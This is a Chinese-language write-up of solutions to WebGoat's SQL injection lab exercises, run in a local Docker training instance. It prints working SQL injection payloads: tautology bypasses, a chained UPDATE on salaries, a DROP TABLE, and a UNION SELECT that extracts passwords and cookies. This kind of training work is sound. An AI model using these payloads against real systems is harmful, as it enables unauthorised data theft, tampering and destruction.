# 渗透测试与安全评估第四章第一节：WebGoat 靶场

### 安装并登录WebGoat靶场

若已有 docker 环境，则直接运⾏
`docker run -it -p 127.0.0.1:8080:8080 -p 127.0.0.1:9090:9090 webgoat/webgoat`
![alt text](pics/1.png)
注册并登录WebGoat靶场
![alt text](pics/2.png)

### WebGoat - A3 Injection - SQL Injection(intro) 部分

#### 1、6、7、8为学习部分

#### 解题部分：

##### SQL Injection (intro) - 2：
使用 SQL 查询：
`SELECT department FROM employees WHERE auth_tan='LO9S2V';`
![alt text](pics/3.png)

##### SQL Injection (intro) - 3：
Data Manipulation Language (DML)数据操作语言
`UPDATE employees SET department = 'Sales' WHERE auth_tan='TA9LL1'`
![alt text](pics/4.png)

##### SQL Injection (intro) - 4：
Data Definition Language (DDL)数据定义语言
`ALTER TABLE employees ADD phone varchar(20)`
![alt text](pics/5.png)

##### SQL Injection (intro) - 5：
Data Control Language (DCL) 数据控制语言
`GRANT all ON grant_rights TO unauthorized_user`
![alt text](pics/6.png)

##### SQL Injection (intro) - 9：
字符串型 SQL 注入
`SELECT * FROM user_data WHERE first_name = 'John' and last_name = 'Smith' or '1' = '1'`
![alt text](pics/7.png)

##### SQL Injection (intro) - 10：
数字型 SQL 注入
`SELECT * From user_data WHERE Login_Count = 1 and userid= 1 or 1=1`
![alt text](pics/8.png)

##### SQL Injection (intro) - 11：
使用字符串 SQL 注入损害机密性
`3SL99A' or 1=1 --`
![alt text](pics/9.png)

##### SQL Injection (intro) - 12：
通过查询链接损害完整性
`3SL99A' or 1=1; UPDATE employees SET SALARY = '99999999' WHERE auth_tan='3SL99A'--`
![alt text](pics/10.png)

##### SQL Injection (intro) - 13：
影响可用性
`or '; drop table access_log --`
![alt text](pics/11.png)

##### 全部通过
![alt text](pics/12.png)

### WebGoat - A3 Injection - SQL Injection(advanced) 部分

#### 1-2为学习部分

#### 解题部分：

##### SQL Injection (advanced) - 3
`Dave' UNION SELECT userid, user_name, password, cookie, null, null, null FROM user_system_data; --`
![alt text](pics/13.png)
![alt text](pics/14.png)

##### SQL Injection (advanced) - 5
通过试验尝试，Burp抓包，布尔盲注和密码爆破一系列操作，得到Tom的用户名为`tom`,密码为：`thisisasecretfortomonly`
![alt text](pics/15.png)

##### SQL Injection (advanced) - 6
题目出错，只有提交键，没有题目内容和提交框。
![alt text](pics/16.png)